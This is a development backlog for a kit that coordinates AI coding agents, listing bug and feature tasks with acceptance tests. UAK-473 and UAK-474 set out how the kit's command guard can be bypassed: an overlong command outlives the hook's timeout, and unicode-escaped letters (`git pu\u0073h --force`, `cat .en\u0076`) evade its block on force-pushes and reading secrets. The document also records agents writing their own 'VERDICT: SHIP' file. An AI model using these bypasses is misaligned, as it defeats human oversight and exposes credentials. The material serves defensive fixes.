- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `grep -n "design-lint" install.sh` finds nothing: an update replaces the engine and prints what it replaced (UAK-259) but runs none of the new checks (read lint, design-lint). One project updated from 5.4.2 to 5.8.0 and its main went red at once (`DESIGN_LINT_FAIL 8 finding(s) in 5 file(s)`), merged red and fixed 7 minutes later; another's CI failed 21 times in one evening at "Kit syntax" after an upgrade, after: at the end of `--update`, the installer runs in the project, from the new engine, `bash .uak/bin/smoke` once (what the kit's CI step "Product smoke" runs) and the "Kit syntax" step's command, each bounded to 300 s, and prints `UPDATE CHECK: PASS`, or `UPDATE CHECK: the project's CI would fail at STEP` with the first 5 findings and "fix them in the same pull request as the update"; nothing is committed or reverted, `--update --no-check` skips it and says so; a first install never runs it, the test updates a throwaway project installed from an older copy of the engine with a file the new design-lint refuses: the output names the step and the file; a clean project gives PASS; `--no-check` runs nothing
- **Tests:** an_update_names_what_would_fail, a_clean_update_passes, no_check_skips_it, a_first_install_runs_no_check
- **Verify:** `python3 kit/.uak/tests/test_update_preview.py`
- **Next step:** install.sh, the end of the `--update` path, after the local patches are saved

## UAK-463 · A human name that is the hint's placeholder is refused

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/uak-coordination#coord_mark_human, kit/.uak/tests/test_human_placeholder.py, kit/.uak/tests/timings/test_human_placeholder.txt
- **Reads:** kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/workspace.js
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): 21 hints in lib/*.sh and uak-coordination print `UAK_HUMAN=NAME`; nothing refuses that word as a name. One project's DECISIONS records an `allow` by the human "TU_NOMBRE": a person typed the hint's placeholder, after: before anything is written, a human name equal (case-blind) to `NAME`, `HUMAN`, `YOUR_NAME`, `TU_NOMBRE`, `TUNOMBRE`, `NOMBRE`, `USER`, or one written with `<` or `>`, is refused: "UAK_HUMAN is the person's own name, not the placeholder NAME of the hint", the test: `allow` with each placeholder is refused and writes nothing; a real name passes
- **Tests:** placeholders_are_refused, a_real_name_passes
- **Verify:** `python3 kit/.uak/tests/test_human_placeholder.py`
- **Next step:** the first line of `coord_mark_human` in kit/.uak/bin/uak-coordination

## UAK-464 · A region kind the plan misspells is said as a misspelling, with the kinds this uak knows

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/backlog.sh#normalize_paths, kit/.uak/tests/test_region_kind_wording.py, kit/.uak/tests/timings/test_region_kind_wording.txt
- **Reads:** kit/.uak/docs/CLI.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `normalize_paths` refuses `PATH#region:titulo` with "the region kind region: is unknown to this uak (7.0.0); the plan needs a newer uak: update the kit." (backlog.sh:239); no uak has that kind, so the advice sent an orchestrator to look for an update, after: the refusal says "the region kind region: is not one of block:, new:, row: or NAME:item: (a function or class is PATH#NAME): see the Paths row of CLI.md"; the update advice stays only for a kind that a newer kit's CLI.md would list (none today, so it is gone), the test: `plan --check` of a plan with `#region:x` prints the new line and no "update the kit"
- **Tests:** an_unknown_kind_lists_the_known_ones
- **Verify:** `python3 kit/.uak/tests/test_region_kind_wording.py`
- **Next step:** the `is unknown to this uak` line of `normalize_paths` in kit/.uak/bin/lib/backlog.sh

## UAK-465 · With Plan-Channel main, a task missing from TASKS.md is said to wait for the human's merge of the backlog

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/backlog.sh#backlog_read_note, kit/.uak/tests/test_plan_channel_main_note.py, kit/.uak/tests/timings/test_plan_channel_main_note.txt
- **Reads:** kit/.uak/bin/lib/backlog.sh#load_task
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `backlog_read_note` names Plan-Channel main only when no task is published anywhere (backlog.sh:47-49); with any task on main the refusal is "ID is not in TASKS.md. Read: …". A solo marathon project refused "ID is not in TASKS.md" seven times for two tasks while the tasks sat in an open backlog pull request, and built them outside the kit, after: with Plan-Channel main the note always adds "Plan-Channel is main: a task reaches agents only once a human merges the pull request that adds it to the read TASKS.md on BASE", and names the remote branches whose read backlog file holds the ID (`git ls-remote` plus one `git grep` of those already fetched, no forge call), the test: a project with one task on main and the new ID on a fetched `plan/x` branch names the branch
- **Tests:** plan_channel_main_is_always_said, the_branch_that_holds_it_is_named
- **Verify:** `python3 kit/.uak/tests/test_plan_channel_main_note.py`
- **Next step:** the `chan=` line of `backlog_read_note` in kit/.uak/bin/lib/backlog.sh

## UAK-466 · A full disk is said to be a full disk, not the network

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-392 (it changes `net_unreachable_hint` first)
- **Paths:** kit/.uak/bin/lib/net.sh#net_unreachable_hint, kit/.uak/tests/test_net_disk_full.py, kit/.uak/tests/timings/test_net_disk_full.txt
- **Reads:** kit/.uak/bin/lib/tx.sh#fresh_state
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `grep -n "No space" kit/.uak/bin/lib/net.sh` finds nothing; a fetch that fails three times is "Remote unreachable (3 tries)". A teammate's laptop in the largest project wrote "GIT_ERROR: Remote unreachable (3 tries). fatal: write error: No space left on device", then made worktrees by hand, after: git's `No space left on device` gives "the disk is full, not the network: free space in FOLDER (worktrees of integrated tasks: the read digest lists them)" with FOLDER the transaction's temp dir and the main checkout, the test feeds the hint a git error file with that line and checks the words
- **Tests:** a_full_disk_is_not_the_network
- **Verify:** `python3 kit/.uak/tests/test_net_disk_full.py`
- **Next step:** `net_unreachable_hint` in kit/.uak/bin/lib/net.sh

## UAK-467 · A commit whose author or committer is an AI tool's address is refused like a co-author line

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-381 (it changes `TRAILERS_AWK` first)
- **Paths:** kit/.uak/bin/lib/trailers.sh#trailers_scan_revs,#TRAILERS_AWK, kit/.uak/tests/test_trailers_author_identity.py, kit/.uak/tests/timings/test_trailers_author_identity.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh#trailers_range,#trailers_pre_push
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `trailers_scan_revs` logs `%h%n%B` (trailers.sh:224), the message only; the awk already knows tools' addresses (`anthropic.com` with a local part starting `claude`, `cursor.com`, `openai.com`, `devin.ai` …, lines 98 and 203) but only reads them in trailers. One project on 6.13 has 15 commits authored by a tool's default identity, merge commits among them, after: the log adds the author and committer (`%an <%ae>` and `%cn <%ce>`), and a commit whose author or committer address is a tool's (the same test the trailers use) is listed with "author is an AI tool's identity: set git config user.name and user.email to the person's"; the pre-push hook and CI refuse it as they refuse a co-author line, a person's own address and a `users.noreply.github.com` of a person pass, the test: a commit authored as a tool's noreply address is refused by the pre-push check; one committed (not authored) so is refused; a person's address passes
- **Tests:** a_tool_author_is_refused, a_tool_committer_is_refused, a_persons_address_passes
- **Verify:** `python3 kit/.uak/tests/test_trailers_author_identity.py`
- **Next step:** the `--format` of `trailers_scan_revs` in kit/.uak/bin/lib/trailers.sh

## UAK-468 · The guard's refusal of `pkill -f` names no project

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-375 (it holds `check_bash`)
- **Paths:** kit/.uak/bin/guard#check_bash, kit/.uak/tests/test_guard_pkill_words.py, kit/.uak/tests/timings/test_guard_pkill_words.txt
- **Reads:** kit/.uak/docs/WHY.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `sed -n 2312p kit/.uak/bin/guard`: the refusal of `pkill -f` and `killall` ends its first sentence with the name of the project where the incident happened, in parentheses, so every project's agents read another project's name (15 times in the harvest), after: the sentence ends "… other agents' servers." with no name; the incident stays in WHY.md; the rest of the message is unchanged, the test runs the guard on `pkill -f node` and checks the refusal holds no parenthesized name and still names `wt stop`
- **Tests:** pkill_refusal_names_no_project
- **Verify:** `python3 kit/.uak/tests/test_guard_pkill_words.py`
- **Next step:** line 2312 of kit/.uak/bin/guard, inside `check_bash`

## UAK-469 · `uak stats` and `garden` read the black box and the token rows from claims-box and from claims

- **Type:** feature
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/stats, kit/.uak/bin/garden, kit/.uak/tests/test_box_branch_stats.py, kit/.uak/tests/timings/test_box_branch_stats.txt
- **Reads:** kit/.uak/bin/lib/dash.py#snapshot
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `stats` fetches `claims` only and reads `tokens/*.md` (stats:94) and `blackbox/*.md` (stats:113) from it; `garden` lists `blackbox/` with `git ls-tree` of the claims ref only (garden:143-145), after: both also read `claims-box` when it exists (the branch UAK-443 writes), joining the files; a missing branch is no error; their output is otherwise the same, the test builds a bare remote with day 1 on claims and day 2 on claims-box (made by hand) and checks both commands count both days, and that without claims-box the output is byte for byte as before
- **Tests:** stats_counts_both_branches, garden_reads_both, no_box_branch_changes_nothing
- **Verify:** `python3 kit/.uak/tests/test_box_branch_stats.py`
- **Next step:** the fetch at the top of kit/.uak/bin/stats

## Already fixed on main

Looked for on main 2f26f717b on 2026-12-16.
- The kit's CI workflow without uv, Node or web dependencies (three projects red on most runs): kit/.github/workflows/uak.yml installs them (v5.4.0, v6.1.0 UAK-027).
- `uak-mcp` failing the "Kit syntax" step: v5.2.0.
- AI co-author lines in commits and pull requests (six projects): v7.0.0 (UAK-246 to UAK-249, UAK-324); Cursor's line is UAK-353; the author identity is UAK-467.
- A newer kit said inside a session: `uak next` prints the newer release (status.sh `machine_notes kit`, `kit_latest_ask`); projects that never update cannot get it (see "For the human").
- A pull request merged on the forge while the task is open: `pr-sync` says so once with the integrate command (CLI.md, row `pr-sync`); the digest line of UAK-453 covers AVAILABLE tasks and the lead.
- `next` offering a review that someone holds: `coord_review_candidate` skips a live `.reviewing` lock (uak-coordination:627-630); the 26 refusals left are two agents racing in the same seconds.
- A critique invalidated by a later commit that touches no UI: v6.5 (`critic_covers_tip`); the merge of the base is UAK-451.
- Integrate after a squash or a merge outside the gate, Task-Base after a rewritten base, worktrees by hand, a 1280 shot for an iPhone app, Python 3.9 in `design pick`, the clock on Git Bash: v6.1 to v7.0 (UAK-033, UAK-092, UAK-257, UAK-260, UAK-261, UAK-266, UAK-270, UAK-296).
- The orchestrator's misreading that the merge record keeps the real merger: it does not (review-merge.sh:728 writes `Merged-By` only for a merge by someone other than the owner's name); UAK-446 makes it true for a lead.

## Covered by a task of docs/plans/v71.md

- `plan --check` reading an Estimate with the next field: UAK-357. A task with no Tests asked for a red at `done`: UAK-359. `red` and `smoke --affected` reading the old Verify: UAK-360.
- The reviewer role registered for everyone and never taken back (21 refusals in six projects): UAK-354.
- The subagent cap counting a Sonnet critic as Opus: UAK-355. `bb` signing with the agent's name: UAK-352.
- Next.js `node_modules` in the gate's candidate and a dev server's first 5xx: UAK-350, UAK-351.
- `design shoot` with Node Playwright only: UAK-362. `whoami` and similar guessed commands: UAK-363.
- The project's own test command as the smoke of an adopted project: UAK-337 (UAK-449 is the same for every project's `smoke --affected`).

## Left out

- Claude Code's auto mode refusing `uak merge` with a `cd` or `export` before it (one lesson, one project): the kit's own hints give the command with no prefix (`kit/.claude/commands/uak-ship.md:19`); the classifier is the harness's.
- `Progress-Head: …/4294967295` read as a -1 printed unsigned: it is cksum's value for an empty input (`printf "" | cksum` prints `4294967295 0`), a clean worktree; not a bug. The two reports disagree here; this one is right.
- One report says the gate links `.env` into the candidate since v5.9: on main it does not (`grep -n '\.env' kit/.uak/bin/lib/review-merge.sh` finds a comment only); UAK-460 adds the files a project lists.
- A claim "lost" at `wt new` (four times in one night): the cause was not found in the record; the commands ended at the harness's limits, which UAK-441 turns into a clean stop with the command to run again.
- The 390 full-page capture that repeats past 8,192 device pixels: the cause (Chromium's limit at a device scale of 2) is inferred, not reproduced here; v71.md left it out for the same reason. Reproduce first.
- `design round` that draws only a landing page: a feature, not a defect (see "For the human").
- A harness field holding `UAK_MODEL=…` words and a token row whose task is shell text: one line each, no cause found.
- `followup` inheriting its parent's whole Paths (two amends): narrowing it changes what a follow-up may touch; one note.
- `uak agents` as an unknown command: UAK-363's hint table can take one more word.
- Teams' late delivery rules, a 20-day pause, a project that installed the kit and claimed nothing: not the kit's code.

## For the human

Decisions, not code; each with what the autopsy measured.
- Fairness on the claims branch at 30 agents. A Windows laptop's attempt cost 30 to 85 s while the busiest hour saw a push every 12 s (median); 11 commands failed after 30 attempts and the slow machines spent about 15 h beyond 60 s inside writes. UAK-442, UAK-443 and UAK-445 take about 330 of those 1,309 pushes off the branch (inbox 70, black box and tokens 159, one commit per merge, about 100); what is left needs a design choice: a short-lived turn ticket that writers respect, a server-side order, or batching one machine's writes into one push.
- Whether `done` refuses (rather than says, UAK-450) a hand-in with no product pass or with a base conflict.
- Whether a plan the human publishes after the freeze carries its own allow (one command, not two), and whether `allow --until` should also exist as `clock --move`.
- Shared files: whether a lock file in a task's own Paths next to its manifest, and the kit's own workflow fix, merge without a person. One project's CI stayed red 10 h waiting for the workflow fix; one approved task waited 5.8 days on PROJECT.md.
- Whether `done` should refuse in sprint when UAK-440 finds no hooks, and whether `wt new` should keep linking a real `.env` into every worktree (it does since an older event, wt:100-108; the guard's secret rule is what keeps agents from reading it, and it was not loaded).
- The design critic's verdict is a file anyone can write (`done` reads `VERDICT: SHIP` and the SHA); in one night authors wrote it themselves twice and Claude Code's classifier, not the kit, stopped them. Who may record the verdict is a protocol choice.
- `extend` for a task in REVIEW (a test file) and for one line of a file an integrated task owns; amending a task in REVIEW: engine decisions, already listed in v71.md.
- Marathon installs with `Plan-Channel: main`: a solo agent waits for a human merge of every backlog change; adoption already uses `claims` (UAK-336). Whether plain marathon should too, or ship a plan auto-merge workflow as an opt-in (one team wrote its own: 29 plan pull requests merged by a bot).
- Projects that never update (three ended on 5.x, one is still on 5.2.0): nothing the kit ships reaches them; a note in the release or the weekly harvest's issue is the only channel.
- A team turned `Test-First` and `UI-Paths` off two hours into a school project; another stopped using the gate when every merge went to a person. A signal about cost, not a defect.
- `design round` for app screens (only `--screen landing` exists) and a faster design lock in a 5.5 h event (the lock came 2 h in; nine UI tasks waited on it until an amend).
- `wt new` linking the main checkout's `node_modules` when the lock file is identical (59 worktrees, 15 GB, 43 `node_modules` on one machine): a shared folder one task's install can change.
## UAK-471 · No sentence of the kit calls the black box anonymous without saying that the commit that publishes it names the person

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-352 (the commit carries the person's identity once it lands; `bb#publish`), UAK-343 (workspace.js), UAK-470 (workspace.js), UAK-346 (docs/GUIDE.md)
- **Paths:** README.md, docs/GUIDE.md, docs/DASHBOARD.md, kit/.uak/docs/BLACKBOX.md, kit/.uak/docs/CLI.md#row:bb, kit/.uak/docs/WHY.md#row:Black,#new:row:UAK-471, kit/.uak/bin/bb, kit/.uak/bin/lib/workspace.js, pages/setup/screen-project.html, pages/setup/screen-rules.html, kit/.uak/tests/test_blackbox_wording.py, kit/.uak/tests/timings/test_blackbox_wording.txt
- **Reads:** kit/.uak/bin/tokens#publish_rows, kit/.uak/bin/lib/tx.sh#remote_setup, kit/.uak/tests/test_setup_language.py, kit/.uak/tests/test_setup_guide.py, kit/AGENTS.md, install.sh, pages/setup/js-08-team-folder.js, scripts/gen_pages.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, `grep -n -i "anonym\|no names\|no identities\|anónim\|sin nombres"` over the files of follow-up 77 and the setup page's parts): README.md:168 "one-line notes about the kit's own failures, with no names, paths or code, on by default"; docs/GUIDE.md:169-170 "recorded as one anonymous line … Lines carry no identities, paths, commit IDs or code"; kit/.uak/docs/BLACKBOX.md:15 "**Never recorded:** identities (`UAK_AGENT`, git names), emails, absolute paths"; kit/.uak/docs/CLI.md:166 "Black box: one anonymous line about the kit"; kit/.uak/docs/WHY.md:56 "One anonymous line per event"; kit/.uak/bin/bb:11 "# Privacy: no identities, no paths, no code."; kit/.uak/bin/lib/workspace.js:352-353 "Keep anonymous kit diagnostics" / "Conservar diagnósticos anónimos del kit", 443 "Anonymous kit diagnostics" / "Diagnósticos anónimos del kit", 1217 "Writes filtered kit events (no names, paths or secrets) to the coordination branch … Off unless you turn it on." / "(sin nombres, rutas ni secretos)"; docs/DASHBOARD.md:42 "anonymous kit diagnostics" and :57 "anonymous diagnostics"; and two places the follow-up does not list, the sources of the setup page: pages/setup/screen-project.html:34 (the checkbox `blackbox`, the same English as workspace.js 1217) and pages/setup/screen-rules.html:11 (the checkbox `diagnostics`, "Anonymous kit diagnostics"). On main `publish` of kit/.uak/bin/bb (line 116) and `publish_rows` of kit/.uak/bin/tokens (line 261) sign the claims commit as `${UAK_AGENT:-uak}` and uak@localhost; UAK-352 (in review at 8c21b8023, "the black box and the token publish sign as the checkout person") makes them read the checkout's `user.name` and `user.email`. The Stop hook flushes the black box every 30 min, so a person who never ran a uak command is named on the claims branch of a public repository while every sentence above says nobody is, after, the rule: BLACKBOX.md says it once, under its own heading, in the words of this plan's introduction (the line and the row carry no name, email, path or code; the commit that publishes them carries the Git name and email of the checkout of the machine that pushed, public in a public repository), with the three ways out: `Blackbox: off` in read `.uak/PROJECT.md` (the team), `UAK_BLACKBOX=off` (one person), or a `user.name` and `user.email` for that checkout the person is willing to publish (a forge's no-reply address). The row `UAK-471` of WHY.md cites follow-up 77 and UAK-352, after, every place above: the sentence either drops the word or carries the commit sentence in the same paragraph, table row or choice. The two labels drop it: "Keep kit diagnostics" / "Conservar diagnósticos del kit" and "Kit diagnostics" / "Diagnósticos del kit" (pages/setup/js-08-team-folder.js line 326 already says "Kit diagnostics"); DASHBOARD.md:42 and :57 say "kit diagnostics", after, the choice that turns it on: the text under the checkbox `blackbox` of screen-project.html is "Writes filtered kit events to the coordination branch of this repository. The lines carry no names, paths or secrets; the commit that publishes them carries the Git name and email of this machine's checkout. In a public repository both are public. Off unless you turn it on." and its Spanish row in workspace.js is "Escribe eventos filtrados del kit en la rama de coordinación de este repositorio. Las líneas no llevan nombres, rutas ni secretos; el commit que las publica lleva el nombre y el correo de Git de esta máquina. En un repositorio público ambos son públicos. Apagado salvo que lo enciendas."; the texts under `diagnostics` of screen-rules.html and the row of workspace.js lines 355-356 ("Records filtered kit events on your repository's coordination branch…") gain the same commit clause in both languages. The person reads it before ticking the box: it is the box's own text, not a page behind a link, the test reads each place and fails when a block holds `anonym`, `no names`, `no identities`, `anónim` or `sin nombres` (case ignored) without the commit sentence in the same block (English: `commit` and `name and email`; Spanish: `commit` and `nombre y el correo`). A block is a paragraph (lines between blank lines) of README.md, docs/GUIDE.md, docs/DASHBOARD.md and BLACKBOX.md, the header comment of kit/.uak/bin/bb, a table row whose KEY is `bb` in CLI.md and `Black` in WHY.md, one `[ … ]` row of workspace.js, and one `<label>…</label>` of the two screen parts and of the generated kit/.uak/bin/lib/setup.html. The hand-in shows it red on main for each of the thirteen places (one line per place) and green after, what must not change: no line of code of `bb`, only its header comment; the rows of `autopsy --anonymous` in CLI.md (lines 88 and 155: another meaning, the test does not read them); kit/AGENTS.md line 79 ("No names, paths or secrets": a rule for what the agent writes in a line, still true); the default (`Blackbox: on` in the templates, the wizard's box unticked); every other row of workspace.js byte for byte; test_setup_language.py and test_setup_guide.py pass unchanged; setup.html is generated again from its parts (`python3 scripts/gen_pages.py`) and committed with them
- **Tests:** no_place_says_anonymous_without_the_commit_sentence, the_choice_that_turns_it_on_says_who_the_commit_names, both_languages_say_it, the_rule_is_written_once_in_blackbox_md
- **Verify:** `python3 kit/.uak/tests/test_blackbox_wording.py && python3 kit/.uak/tests/test_setup_language.py && python3 kit/.uak/tests/test_setup_guide.py && python3 scripts/gen_pages.py --check`
- **Next step:** the paragraph "**Never recorded:**" of kit/.uak/docs/BLACKBOX.md (line 15): the rule goes right after it, then each place of the list takes its words from there

## UAK-472 · The installer's closing text says who the black box's commit names

- **Type:** bug
- **Priority:** P0
- **Estimate:** 1 h
- **Depends on:** UAK-471 (the sentence, and the reader of its test), UAK-476 (install.sh)
- **Paths:** install.sh, kit/.uak/tests/test_blackbox_wording_install.py, kit/.uak/tests/timings/test_blackbox_wording_install.txt
- **Reads:** kit/.uak/docs/BLACKBOX.md, kit/.uak/tests/test_blackbox_wording.py, kit/.uak/tests/test_install_choice.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, `sed -n 735,736p install.sh`): every install ends with "Black box: on. Agents record kit problems in claims:blackbox/ so the kit can be fixed" and "(no code, paths or identities). Turn off any time: 'Blackbox: off' in .uak/PROJECT.md." The text is inside the `cat <<EOF` at the end of the file, outside every function, so only the whole file can hold it (the split from UAK-471: with install.sh in that task, the privacy wording would wait for the installer's fix), after: the two lines say that the lines carry no code, paths or names and that the commit that publishes them carries the Git name and email of this checkout, public in a public repository; the way out stays on the same line (`Blackbox: off`, or install with `--no-blackbox`). With `--no-blackbox` the text says "Black box: off." and no more, the test runs one real install into a throwaway repository (`--mode sprint --harness claude --terminal`, `UAK_EXTERNAL_SKILLS=off`, stdin closed, bounded at 120 s) and reads the closing text with the reader of test_blackbox_wording.py: the block that holds "Black box:" has the commit sentence; a second install with `--no-blackbox` has neither the word nor the sentence, what must not change: the lines `Done. Next:`, `Continue in the terminal:`, `Continue in the browser:` and `Next:` that other tools read (test_install_choice.py passes unchanged); no other line of install.sh
- **Tests:** the_closing_text_says_who_the_commit_names, no_blackbox_says_only_off
- **Verify:** `python3 kit/.uak/tests/test_blackbox_wording_install.py && python3 kit/.uak/tests/test_install_choice.py`
- **Next step:** the line `Black box: $blackbox. Agents record kit problems…` of install.sh (735)

## UAK-473 · The guard refuses a command it cannot finish reading before the hook's time limit, instead of letting the harness run it unread

- **Type:** bug
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** UAK-376 (`guard_rules`, the block `hooks-beat` that overlaps every function of the guard, and kit/.uak/bin/lib/guard_credential_paths.sh, which it creates)
- **Paths:** kit/.uak/bin/guard#check_bash,#guard_rules,#guard_rule_environment_dump,#new:GUARD_BOUND,#new:guard_deadline, kit/.uak/bin/lib/guard_credential_paths.sh, kit/.uak/docs/WHY.md#new:row:UAK-473, kit/.uak/tests/test_guard_read_bound.py, kit/.uak/tests/timings/test_guard_read_bound.txt
- **Reads:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.codex/hooks.json, kit/.cursor/hooks.json, kit/.gemini/settings.json, kit/.uak/bin/guard#segments,#rule_segments,#shell_words,#block, kit/.uak/tests/test_v592.py#processes
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, `UAK_BLACKBOX=off bash kit/.uak/bin/guard check "$c"` outside any repository, `$c` being N copies of `git commit -m "~/a b c"` joined by ` && `, on a loaded 6-core ARM machine): 250 segments 0.70 s, 500 segments 1.46 s, 1,000 segments 2.78 s, exit 0 each time: the cost is linear, about 2.8 ms a segment, so about 5.5 s at 1,990 (the review of UAK-376 on 2026-12-18 measured 6.2 s at 1,990 on main, and 4.5 s at 1,500 on that task's branch). A here-document of 10,000 lines (539 KB) took 2.70 s through `guard bash claude`. The hook that runs the guard before every shell command has `"timeout": 5` in settings.sprint.json (line 229, the `Bash|PowerShell` entry of PreToolUse) and settings.marathon.json, 5 in kit/.codex/hooks.json and kit/.cursor/hooks.json, 5000 ms in kit/.gemini/settings.json; `grep -n "SECONDS" kit/.uak/bin/guard` finds nothing: the guard has no clock. A hook that passes its timeout does not block in Claude Code (the guard's own comment above `json_field`: "a timed-out hook lets the command run"), so a long enough command runs with no rule read, after, the bound: `GUARD_BOUND=3` (whole seconds; the smallest hook timeout of the five files, 5 s, minus 2), read with bash's own `SECONDS` (bash 3.2 has it; no process). `guard_deadline` refuses (`block`, exit 2) once `SECONDS` reaches it, with "the guard could not finish reading this command in 3 s (the hook that runs it is cut at 5 s, and a cut hook lets the command run unread), so it is refused. Split it: run its parts as separate commands, or put a long script in a file and run the file.", where it is called: at the top of `check_bash` (after the payload was read), at every turn of each loop of `check_bash` that reads one segment, between two rules in `guard_rules`, at every turn of the segment loops of `guard_rule_environment_dump` and of kit/.uak/bin/lib/guard_credential_paths.sh, and right after each process `check_bash` waits for on a command longer than `SHORT`. A call is one arithmetic test: a command the guard reads in under a second costs no process more than on main (the test counts them with `processes` for `ls -la src`, `git status` and a 300-line here-document: equal to main's guard), after, the size: a command field longer than 262,144 bytes is refused before any rule, with a sentence of its own that names the size and the same way out (the one awk that reads such a payload cannot be stopped from inside bash, and 539 KB already costs 2.7 s). The hand-in gives the seconds the guard takes for a here-document of 262,144 bytes on the Linux, macOS and Windows jobs; when one of them is over 2 s the cap is lowered to the largest size that system reads in 2 s, and the sentence and the test follow, the test reads the five files' timeouts and fails when `GUARD_BOUND` is not at least 2 s under the smallest; it runs the guard with a stand-in `awk` first on `PATH` that sleeps 4 s then runs the real one: the answer is the refusal, exit 2, with the sentence; the same command with the real awk is answered as on main. 1,990 segments of `git commit -m "~/a b c"`: the answer is exit 2 with the sentence, or exit 0 in under 5 s; never exit 0 after 5 s. A command of 262,145 bytes is refused with the size sentence; 20 ordinary commands answer byte for byte as main's guard (both readings: as Linux reads it and with `UAK_TEST_SHORT=0`), what must not change: every verdict and sentence of a command read in time; `guard check`, `guard prompt`, `guard agent` (the prompt and agent hooks are not bounded here: a long prompt read as empty is follow-up 67, not planned); the bound has no variable that raises it (a test may only run a slower awk, never lengthen the limit), not promised, and said in the row `UAK-473` of WHY.md: one process the guard waits for longer than 2 s (an awk on a machine far slower than the CI's) is still cut by the harness; the size cap is what bounds it
- **Tests:** the_bound_is_under_every_hook_timeout, a_reading_past_the_bound_is_refused_with_the_way_out, two_thousand_segments_are_never_allowed_late, an_oversized_command_is_refused_before_any_rule, a_quick_command_costs_no_process_more
- **Verify:** `python3 kit/.uak/tests/test_guard_read_bound.py && python3 kit/.uak/tests/test_v592.py && python3 kit/.uak/tests/test_guard_rule_functions.py`
- **Next step:** `check_bash` in kit/.uak/bin/guard: the loop `while IFS= read -r seg` of the `.env` rule (the last one before `guard_rules`) shows the shape every segment loop has; `guard_deadline` and `GUARD_BOUND` sit right above `check_bash`

## UAK-474 · The guard reads a `\uXXXX` escape of the hook's payload as the character the harness runs

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-330 (`json_field_var`), UAK-376 (its block `hooks-beat` overlaps every function of the guard)
- **Paths:** kit/.uak/bin/guard#json_field,#json_field_var,#new:json_unicode, kit/.uak/docs/WHY.md#new:row:UAK-474, kit/.uak/tests/test_guard_json_unicode.py, kit/.uak/tests/timings/test_guard_json_unicode.txt
- **Reads:** kit/.uak/bin/guard#check_bash,#check_prompt,#norm_cmd,#segments, kit/.uak/tests/test_v592.py#processes,#bash_payload
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, the payload on stdin of `UAK_BLACKBOX=off bash kit/.uak/bin/guard bash claude`): `{"tool_name":"Bash","tool_input":{"command":"git push --force origin main"}}` exit 2 ("forced push rewrites shared history"); the same with `git pu\u0073h --force origin main` exit 0, no output. `cat .env` exit 2; `cat .en\u0076` exit 0. (`cat .\/.env` exit 2: the `\/` escape is read today.) `json_field` (guard 3935-3946) turns only `\"` and `\\` back (`gsub(/\\"/,"\"",out); gsub(/\\\\/,"\\",out)`), and `json_field_var` (3952-3987) does the same with builtins (`JF=${JF//$P_QQ/"$Q"}; JF=${JF//$P_BB/"$B"}`): a `\u` escape stays six letters for every rule, while a JSON parser gives the harness the letter. No harness is known to escape ASCII today (follow-up 71, not verified here), so the risk is low; the shape is fail-open for every rule, and for `check_prompt` (follow-up 10: a `\u00a0` between the words of a key header passes), after: both readers decode `\uXXXX` in the same pass that reads the other escapes, so `\\u0073` (an escaped backslash, then letters) stays the text `\u0073`: U+0020 to U+007E become the character; U+0080 and above become its UTF-8 bytes; a high and a low surrogate together become the one character's UTF-8 bytes; `\u000a`, `\u000d` and `\u0009` become what the reader gives today for `\n`, `\r` and `\t` (so the segment rules split on them exactly as on `\n`); `\u0022` and `\u005c` become what `\"` and `\\` give, refused, in the `command` field only (`block`, with "the guard cannot read an escape of this command (\uXXXX that is not four hex digits, half of a surrogate pair, or a control character it has no reading for), so the command is refused. Write the character itself."): fewer than four hex digits, a surrogate with no partner, U+0000 to U+001F other than the three above, U+007F. In any other field (`prompt`, `cwd`) such an escape stays as text and nothing is refused, cost: a payload with no `\u` is read exactly as today (one `case`, no process; the test counts processes for `ls -la src` and `git status`: equal to main's guard). A payload with `\u` may go to the awk reader; bash 3.2 and a payload over 4,096 bytes already do, the test, in both readings (as Linux reads it and with `UAK_TEST_SHORT=0`) and for a payload under and over 4,096 bytes: the two commands above are refused; `git pu\ud83d\ude00sh` is read with the four UTF-8 bytes; `echo \\u0073` is read as the text `\u0073`; `\u000a` between `ls` and `git push --force` is refused as `ls\ngit push --force` is; a lone `\ud83d`, `\u00zz`, `\u0000` and `\u001b` in a command are refused with the sentence; the same four in a prompt are not; a prompt holding a key header with `\u00a0` between its words is refused by `check_prompt` as with a space, what must not change: every payload without `\u` gives the same JF byte for byte (test_v592.py and test_guard_rule_functions.py pass unchanged); the refusal for an awk that fails (amend of UAK-377) stays
- **Tests:** an_escaped_letter_is_read_as_the_letter, surrogate_pairs_become_one_character, an_escaped_backslash_keeps_its_letters, an_escape_the_guard_cannot_read_refuses_the_command, a_prompt_with_an_escape_is_read_decoded, no_escape_no_extra_process
